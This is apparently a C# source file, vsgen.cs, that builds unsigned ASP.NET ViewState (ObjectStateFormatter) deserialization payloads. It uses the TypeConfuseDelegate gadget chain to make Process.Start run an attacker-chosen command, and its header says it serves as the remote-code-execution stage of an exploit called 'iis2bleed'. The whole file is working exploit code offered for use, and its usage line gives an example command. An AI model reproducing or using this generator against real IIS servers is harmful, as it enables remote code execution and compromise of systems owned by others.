// vsgen.cs - minimal unsigned LosFormatter payload generator for the
// iis2bleed RCE stage. No ysoserial required.
//
// Usage (after compiling with csc.exe /r:System.Web.dll):
//     vsgen.exe <fileName> <arguments>
// e.g. vsgen.exe cmd "/c whoami > C:\Windows\Temp\who.txt"
//
// Prints the base64 unsigned ObjectStateFormatter payload on stdout, ready
// for: iis2bleed_rce.py --upayload <base64> ...
//
// The TypeConfuseDelegate gadget technique is by James Forshaw, as
// implemented in ysoserial.net (MIT). This is a standalone reimplementation.
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Web.UI;

class Program
{
    static object BuildGadget(string fileName, string arguments)
    {
        Delegate da = new Comparison<string>(String.Compare);
        Comparison<string> d = (Comparison<string>)MulticastDelegate.Combine(da, da);
        IComparer<string> comp = Comparer<string>.Create(d);
        SortedSet<string> set = new SortedSet<string>(comp);
        set.Add(fileName);
        set.Add(arguments);

        FieldInfo fi = typeof(MulticastDelegate).GetField(
            "_invocationList", BindingFlags.NonPublic | BindingFlags.Instance);
        object[] invokeList = d.GetInvocationList();
        invokeList[1] = new Func<string, string, Process>(Process.Start);
        fi.SetValue(d, invokeList);
        return set;
    }

    static int Main(string[] argv)
    {
        if (argv.Length < 2)
        {
            Console.Error.WriteLine("usage: vsgen.exe <file> <args>");
            return 2;
        }
        object gadget = BuildGadget(argv[0], argv[1]);
        ObjectStateFormatter formatter = new ObjectStateFormatter();
        // Serialize returns the base64 text exactly as ASP.NET would put it
        // in __VIEWSTATE (before the MAC is appended).
        Console.WriteLine(formatter.Serialize(gadget));
        return 0;
    }
}
